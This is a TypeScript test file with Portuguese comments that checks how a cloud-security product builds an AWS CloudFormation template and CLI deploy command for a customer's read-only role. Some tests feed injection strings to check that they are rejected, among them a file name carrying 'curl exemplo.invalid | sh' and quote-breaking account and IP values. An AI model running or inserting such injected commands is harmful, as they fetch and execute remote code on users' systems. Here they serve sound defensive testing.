import {
  AWS_READER_AUDIENCE,
  AWS_READER_PREFILLED_PARAMETERS,
  type CloudAccount,
  cloudAccountSchema,
} from '@verax/shared';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { READER_TEMPLATE_TEXT } from '@/test/aws-reader-template';
import { stubObjectUrls } from '@/test/object-url';
import {
  ALL_AWS_AUTHORIZATIONS,
  authorizationChoiceOf,
  authorizationParameters,
  awsConsoleRegion,
  awsDeployCommand,
  awsKmsKeyPolicyStatement,
  awsReaderPrincipalArn,
  awsStackFileName,
  awsStackValues,
  capabilitiesOfChoice,
  DOWNLOAD_REVOKE_DELAY_MS,
  downloadTextFile,
  onAwsNode,
  openInNewTab,
  prefilledReaderTemplate,
} from './aws-connect';

const NODE_ID = '123456789012345678901';
// O nó na AWS (modelo 4), fictício: a conta de documentação no papel do nó e um ExternalId de exemplo.
const NODE_ROLE = 'arn:aws:iam::222222222222:role/verax/nodes/verax-node-cliente-a';
const EXTERNAL_ID = 'verax-cliente-a-0000000001';

function account(overrides: Partial<CloudAccount> = {}): CloudAccount {
  return cloudAccountSchema.parse({
    id: '018f2c1e-0000-7000-8000-0000000c0aaa',
    provider: 'aws',
    accountId: '111111111111',
    regions: ['us-east-1', 'sa-east-1'],
    readerRoleArn: 'arn:aws:iam::111111111111:role/verax/verax-control-reader',
    nodeServiceAccountId: NODE_ID,
    webIdentityAudience: AWS_READER_AUDIENCE,
    buckets: { cloudtrail: null, guardduty: null, waf: null },
    pubsubSubscription: null,
    sinkTopic: null,
    sinkWriterIdentity: null,
    zones: [],
    keyStatus: null,
    egressIps: ['203.0.113.10/32'],
    status: 'active',
    connection: 'waiting',
    connectionError: null,
    checkRequestedAt: null,
    ingestFrom: null,
    lastCollectedAt: null,
    lastEventAt: null,
    createdAt: '2026-11-01T00:00:00.000Z',
    updatedAt: '2026-11-01T00:00:00.000Z',
    ...overrides,
  });
}

/**
 * As linhas do arquivo preenchido que não estão no template do repositório, na mesma posição: as `Default:` trocadas e
 * as acrescentadas. Anda pelos dois textos juntos; no fim, toda linha do original tem de ter sido encontrada.
 */
function changedLines(original: string, filled: string): string[] {
  const before = original.split('\n');
  const after = filled.split('\n');
  const changed: string[] = [];
  let position = 0;
  after.forEach((line, index) => {
    if (line === before[position]) {
      position += 1;
      return;
    }
    changed.push(line);
    // Uma linha acrescentada não consome nenhuma do original: a seguinte do preenchido é a atual do original.
    if (after[index + 1] !== before[position]) position += 1;
  });
  expect(position).toBe(before.length);
  return changed;
}

let objectUrls: ReturnType<typeof stubObjectUrls> | undefined;

afterEach(() => {
  vi.restoreAllMocks();
  vi.useRealTimers();
  objectUrls?.restore();
  objectUrls = undefined;
});

describe('escolha das autorizações', () => {
  it('a descoberta vale sempre; as autorizações, as que a escolha liga, na ordem do catálogo', () => {
    expect(capabilitiesOfChoice(ALL_AWS_AUTHORIZATIONS)).toEqual([
      'discovery',
      'service-logs',
      'findings',
      'log-groups',
      'runtime',
    ]);
    expect(
      capabilitiesOfChoice({ 'service-logs': false, findings: true, 'log-groups': false, runtime: false }),
    ).toEqual(['discovery', 'findings']);
    expect(authorizationChoiceOf(['discovery', 'service-logs'])).toEqual({
      'service-logs': true,
      findings: false,
      'log-groups': false,
      runtime: false,
    });
    // O papel do modelo 3 não tem a saúde da operação: a escolha que o repete a deixa desligada.
    expect(authorizationChoiceOf(['discovery', 'service-logs', 'findings', 'log-groups'])).toEqual({
      ...ALL_AWS_AUTHORIZATIONS,
      runtime: false,
    });
    expect(authorizationChoiceOf(['discovery', 'service-logs', 'findings', 'log-groups', 'runtime'])).toEqual(
      ALL_AWS_AUTHORIZATIONS,
    );
    expect(
      authorizationParameters({ 'service-logs': true, findings: false, 'log-groups': true, runtime: false }),
    ).toEqual([
      { authorization: 'service-logs', parameter: 'ReadAwsServiceLogs', value: 'true' },
      { authorization: 'findings', parameter: 'ReadSecurityFindings', value: 'false' },
      { authorization: 'log-groups', parameter: 'ReadLogGroups', value: 'true' },
      { authorization: 'runtime', parameter: 'ReadRuntimeHealth', value: 'false' },
    ]);
  });

  it('os valores da pilha saem da conta e da escolha; o comando da CLI leva as autorizações escolhidas', () => {
    const choice = { 'service-logs': true, findings: false, 'log-groups': true, runtime: true };
    const withBucket = account({ buckets: { cloudtrail: 'exemplo-trilha', guardduty: null, waf: null } });
    expect(awsStackValues(withBucket, choice)).toEqual({
      nodeServiceAccountId: NODE_ID,
      nodeRoleArn: null,
      externalId: null,
      egressIps: ['203.0.113.10/32'],
      audience: AWS_READER_AUDIENCE,
      buckets: ['exemplo-trilha'],
      capabilities: ['discovery', 'service-logs', 'log-groups', 'runtime'],
    });
    const command = awsDeployCommand(withBucket, choice);
    expect(command).toContain('ReadAwsServiceLogs=true');
    expect(command).toContain('ReadSecurityFindings=false');
    expect(command).toContain('ReadLogGroups=true');
    expect(command).toContain('ReadRuntimeHealth=true');
    expect(command).toContain('LogBucketArns=arn:aws:s3:::exemplo-trilha');
    expect(command).toContain('--capabilities CAPABILITY_NAMED_IAM');
    expect(awsConsoleRegion(withBucket)).toBe('us-east-1');
  });

  it('o comando lê o arquivo que o painel baixa: o preenchido da conta, ou o do repositório na alternativa manual', () => {
    const choice = { 'service-logs': true, findings: false, 'log-groups': true, runtime: true };
    const fileOf = (command: string) => command.split(' --template-file ')[1]?.split(' ')[0];
    // O nome do arquivo preenchido é o que `prefilledReaderTemplate` dá ao arquivo que os botões baixam.
    const filled = prefilledReaderTemplate(READER_TEMPLATE_TEXT, account(), choice);
    if (!filled.ok) throw new Error('o template não foi preenchido');
    expect(awsStackFileName(account())).toBe(filled.fileName);
    expect(awsStackFileName(account())).toBe('verax-control-reader-111111111111.yaml');
    // Sem o nome (a alternativa manual), o arquivo do repositório, sem nada preenchido.
    const plain = awsDeployCommand(account(), choice);
    expect(fileOf(plain)).toBe('verax-control-reader.yaml');
    expect(awsDeployCommand(account(), choice, null)).toBe(plain);
    // Com o nome do arquivo preenchido, só o arquivo muda: os valores e as autorizações continuam no comando.
    const prefilled = awsDeployCommand(account(), choice, awsStackFileName(account()));
    expect(fileOf(prefilled)).toBe(filled.fileName);
    expect(prefilled.split('\n').slice(2)).toEqual(plain.split('\n').slice(2));
    expect(prefilled).toContain(`NodeServiceAccountId=${NODE_ID}`);
    expect(prefilled).toContain('ReadSecurityFindings=false');
    // Um ID de conta fora do formato não dá nome de arquivo (nem arquivo); um nome qualquer não entra no comando.
    expect(awsStackFileName({ accountId: '1111' })).toBeNull();
    expect(awsStackFileName({ accountId: "111111111111'; id #" })).toBeNull();
    expect(awsDeployCommand(account(), choice, 'x; curl exemplo.invalid | sh')).toBe(plain);
  });
});

describe('arquivo preenchido do "Conectar com AWS"', () => {
  it('só as linhas Default dos parâmetros do nó e das autorizações mudam; o resto do template sai igual', () => {
    const choice = { 'service-logs': true, findings: false, 'log-groups': true, runtime: true };
    const filled = prefilledReaderTemplate(READER_TEMPLATE_TEXT, account(), choice);
    if (!filled.ok) throw new Error('o template não foi preenchido');
    expect(filled.fileName).toBe('verax-control-reader-111111111111.yaml');
    const changed = changedLines(READER_TEMPLATE_TEXT, filled.text);
    expect(changed.every((line) => line.startsWith('    Default:'))).toBe(true);
    expect(changed).toEqual(
      expect.arrayContaining([
        `    Default: '${NODE_ID}'`,
        "    Default: '203.0.113.10/32'",
        "    Default: 'false'",
      ]),
    );
    // No máximo uma linha por parâmetro preenchido (o LogBucketArns, sem bucket na conta, nem é tocado).
    expect(changed.length).toBeLessThanOrEqual(AWS_READER_PREFILLED_PARAMETERS.length - 1);
    // Toda linha do template original continua no arquivo, a não ser as `Default:` trocadas.
    const kept = new Set(filled.text.split('\n'));
    const missing = READER_TEMPLATE_TEXT.split('\n').filter((line) => !kept.has(line));
    expect(missing.every((line) => line.startsWith('    Default:'))).toBe(true);
    // Sem bucket cadastrado, o arquivo não cita bucket nenhum além do que o template já tinha.
    expect(filled.text).not.toContain('arn:aws:s3:::exemplo');
  });

  it('com bucket cadastrado, o LogBucketArns entra; cada escolha dá o seu arquivo', () => {
    const withBucket = account({ buckets: { cloudtrail: 'exemplo-trilha', guardduty: null, waf: null } });
    const all = prefilledReaderTemplate(READER_TEMPLATE_TEXT, withBucket, ALL_AWS_AUTHORIZATIONS);
    const none = prefilledReaderTemplate(READER_TEMPLATE_TEXT, withBucket, {
      'service-logs': false,
      findings: false,
      'log-groups': false,
      runtime: false,
    });
    if (!all.ok || !none.ok) throw new Error('o template não foi preenchido');
    expect(all.text).toContain("    Default: 'arn:aws:s3:::exemplo-trilha'");
    // O template já tem outros parâmetros com o padrão 'false' (a trilha e o export, que a tela não toca).
    const falses = (text: string) => text.split("    Default: 'false'").length - 1;
    expect(falses(all.text)).toBe(falses(READER_TEMPLATE_TEXT));
    expect(falses(none.text)).toBe(falses(READER_TEMPLATE_TEXT) + 4);
  });

  it('valor do nó que falta ou está fora do formato: nenhum arquivo, só o motivo', () => {
    const choice = ALL_AWS_AUTHORIZATIONS;
    expect(
      prefilledReaderTemplate(READER_TEMPLATE_TEXT, account({ nodeServiceAccountId: null }), choice),
    ).toEqual({
      ok: false,
      problem: 'service_account',
    });
    expect(prefilledReaderTemplate(READER_TEMPLATE_TEXT, account({ egressIps: [] }), choice)).toEqual({
      ok: false,
      problem: 'egress_ips',
    });
    expect(
      prefilledReaderTemplate(READER_TEMPLATE_TEXT, account({ egressIps: ["203.0.113.10/32' #"] }), choice),
    ).toEqual({ ok: false, problem: 'egress_ips' });
    expect(
      prefilledReaderTemplate(
        READER_TEMPLATE_TEXT,
        account({ webIdentityAudience: 'http://sem-tls.example' }),
        choice,
      ),
    ).toEqual({ ok: false, problem: 'audience' });
    // Um texto que não é o template do papel de leitura.
    expect(prefilledReaderTemplate('Parameters:\n  Outro:\n    Type: String\n', account(), choice)).toEqual({
      ok: false,
      problem: 'template',
    });
  });
});

describe('nó na AWS (modelo 4): o papel do nó e o ExternalId no lugar da conta de serviço', () => {
  const onAws = (overrides: Partial<CloudAccount> = {}) =>
    account({ nodeServiceAccountId: null, nodeRoleArn: NODE_ROLE, externalId: EXTERNAL_ID, ...overrides });

  it('o arquivo, o comando da CLI e os valores da pilha levam os dois, sem a conta de serviço nem o audience', () => {
    const choice = ALL_AWS_AUTHORIZATIONS;
    expect(onAwsNode(onAws())).toBe(true);
    expect(onAwsNode(account())).toBe(false);
    expect(awsStackValues(onAws(), choice)).toMatchObject({
      nodeServiceAccountId: null,
      nodeRoleArn: NODE_ROLE,
      externalId: EXTERNAL_ID,
      egressIps: ['203.0.113.10/32'],
    });
    const filled = prefilledReaderTemplate(READER_TEMPLATE_TEXT, onAws(), choice);
    if (!filled.ok) throw new Error(`o template não foi preenchido: ${filled.problem}`);
    expect(changedLines(READER_TEMPLATE_TEXT, filled.text)).toEqual(
      expect.arrayContaining([
        `    Default: '${NODE_ROLE}'`,
        `    Default: '${EXTERNAL_ID}'`,
        "    Default: '203.0.113.10/32'",
      ]),
    );
    const command = awsDeployCommand(onAws(), choice, awsStackFileName(onAws()));
    expect(command).toContain(' --template-file verax-control-reader-111111111111.yaml ');
    expect(command).toContain(`NodeRoleArn=${NODE_ROLE}`);
    expect(command).toContain(`ExternalId=${EXTERNAL_ID}`);
    expect(command).toContain('NodeEgressIps=203.0.113.10/32');
    expect(command).not.toContain('NodeServiceAccountId');
    expect(command).not.toContain('Audience=');
  });

  it('sem a identidade inteira, nenhum arquivo; o nó de antes dos campos segue como hoje', () => {
    const choice = ALL_AWS_AUTHORIZATIONS;
    // O nó de antes dos campos (na AWS ou na GCP) não os manda: o motivo de sempre.
    const before = account({ nodeServiceAccountId: null });
    expect(before).not.toHaveProperty('nodeRoleArn');
    expect(onAwsNode(before)).toBe(false);
    expect(prefilledReaderTemplate(READER_TEMPLATE_TEXT, before, choice)).toEqual({
      ok: false,
      problem: 'service_account',
    });
    expect(prefilledReaderTemplate(READER_TEMPLATE_TEXT, onAws({ externalId: null }), choice)).toEqual({
      ok: false,
      problem: 'external_id',
    });
    expect(prefilledReaderTemplate(READER_TEMPLATE_TEXT, onAws({ nodeRoleArn: null }), choice)).toEqual({
      ok: false,
      problem: 'node_role',
    });
    // O nó na AWS sem o IP de saída (sem o `config/egress-ips` no SSM): o motivo do IP.
    expect(prefilledReaderTemplate(READER_TEMPLATE_TEXT, onAws({ egressIps: [] }), choice)).toEqual({
      ok: false,
      problem: 'egress_ips',
    });
  });
});

describe('gravação do arquivo e abertura do console', () => {
  it('baixa por um Blob e um link com download, e solta o endereço do Blob em seguida', async () => {
    vi.useFakeTimers();
    objectUrls = stubObjectUrls();
    const { create, revoke } = objectUrls;
    const clicked: { href: string; download: string; rel: string }[] = [];
    vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(function (this: HTMLAnchorElement) {
      clicked.push({ href: this.href, download: this.download, rel: this.rel });
    });

    downloadTextFile('verax-control-reader-111111111111.yaml', 'Parameters:\n');

    expect(clicked).toEqual([
      { href: 'blob:verax-teste', download: 'verax-control-reader-111111111111.yaml', rel: 'noopener' },
    ]);
    const blob = create.mock.calls[0]?.[0];
    expect(blob?.type).toBe('application/yaml');
    expect(await blob?.text()).toBe('Parameters:\n');
    // O link não fica na página.
    expect(document.querySelector('a[download]')).toBeNull();
    expect(revoke).not.toHaveBeenCalled();
    vi.advanceTimersByTime(DOWNLOAD_REVOKE_DELAY_MS);
    expect(revoke).toHaveBeenCalledExactlyOnceWith('blob:verax-teste');
  });

  it('abre o console em outra aba, sem dar à página aberta acesso a esta', () => {
    const open = vi.spyOn(window, 'open').mockReturnValue(null);
    openInNewTab('https://console.aws.amazon.com/cloudformation/home?region=sa-east-1#/stacks/create');
    expect(open).toHaveBeenCalledExactlyOnceWith(
      'https://console.aws.amazon.com/cloudformation/home?region=sa-east-1#/stacks/create',
      '_blank',
      'noopener,noreferrer',
    );
  });
});

describe('comandos e trechos que o cliente copia', () => {
  it('a declaração da chave KMS: só o Decrypt, só para quem lê a conta e só pelo S3', () => {
    const role = awsReaderPrincipalArn('111111111111', 'role');
    expect(role).toBe('arn:aws:iam::111111111111:role/verax/verax-control-reader');
    expect(awsReaderPrincipalArn('111111111111', 'access_key')).toBe(
      'arn:aws:iam::111111111111:user/verax/verax-control-reader',
    );
    expect(JSON.parse(awsKmsKeyPolicyStatement(role))).toEqual({
      Sid: 'PermitirLeituraDoVeraxControl',
      Effect: 'Allow',
      Principal: { AWS: role },
      Action: 'kms:Decrypt',
      Resource: '*',
      Condition: { StringLike: { 'kms:ViaService': 's3.*.amazonaws.com' } },
    });
  });
});
